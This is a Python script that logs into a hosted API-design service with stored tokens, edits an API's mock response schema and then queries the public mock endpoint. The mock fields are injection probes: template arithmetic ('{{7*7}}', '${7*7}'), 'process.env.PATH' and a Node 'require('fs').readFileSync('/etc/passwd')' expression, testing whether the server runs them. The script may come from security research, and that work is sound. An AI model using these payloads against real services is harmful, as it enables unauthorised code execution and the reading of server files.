import json, ssl, urllib.request, urllib.error
BASE="https://api.eu.apidog.com"
TOK=open('/root/i85633/tok').read().strip(); DEV="e29ac6b9d69c"; TEAM=19780
PID=int(open('/root/i85633/pid').read()); APIID=int(open('/root/i85633/apiid').read())
MT=open('/root/i85633/mocktok').read().strip()
def call(method,path,body=None):
    H={'Authorization':TOK,'X-Device-Id':DEV,'X-Client-Version':'2.8.57','X-Client-Mode':'WEB','Origin':'https://app.eu.apidog.com','Accept':'application/json','Content-Type':'application/json','User-Agent':'Mozilla/5.0','X-Team-Id':str(TEAM),'X-Project-Id':str(PID)}
    data=json.dumps(body).encode() if body is not None else None
    r=urllib.request.Request(BASE+path,data=data,method=method,headers=H)
    try:
        x=urllib.request.urlopen(r,timeout=30); return x.status,x.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e: return e.code,e.read().decode('utf-8','replace')
    except Exception as e: return -1,repr(e)
def hit():
    ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    r=urllib.request.Request("https://mock.eu.apidog.com/m1/%d-0-default/probe?apidogToken=%s"%(PID,MT))
    try:
        x=urllib.request.urlopen(r,timeout=12,context=ctx); return x.status,x.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e: return e.code,e.read().decode('utf-8','replace')
    except Exception as e: return -1,repr(e)
s,b=call('GET','/api/v1/api-details/%d'%APIID); d=json.loads(b)['data']
props={
 'a':{"type":"string","x-apidog-mock":"7*7"},
 'b':{"type":"string","x-apidog-mock":"process.env.PATH"},
 'c':{"type":"string","x-apidog-mock":"@word"},
 'd':{"type":"string","x-apidog-mock":"{{7*7}}"},
 'e':{"type":"string","x-apidog-mock":"require('fs').readFileSync('/etc/passwd','utf8').slice(0,40)"},
 'f':{"type":"string","x-apidog-mock":"${7*7}"},
 'g':{"type":"string","x-apidog-mock":"7+7"},
}
d['mockScript']={"enable":False,"value":""}
d['responses']=[{"id":"1","name":"Success","code":200,"contentType":"json","jsonSchema":{"type":"object","properties":props},"itemSchema":{},"description":"","mediaType":"application/json","headers":[]}]
s,b=call('PUT','/api/v1/api-details/%d'%APIID,d)
print('PUT',s,b[:100].replace('\n',' '))
print('HIT',hit())
# also try x-apidog-mock as object with expression / mock type
props2={k:{'type':'string','x-apidog-mock':v if not isinstance(v,str) else v,'mock':v} for k,v in props.items()}
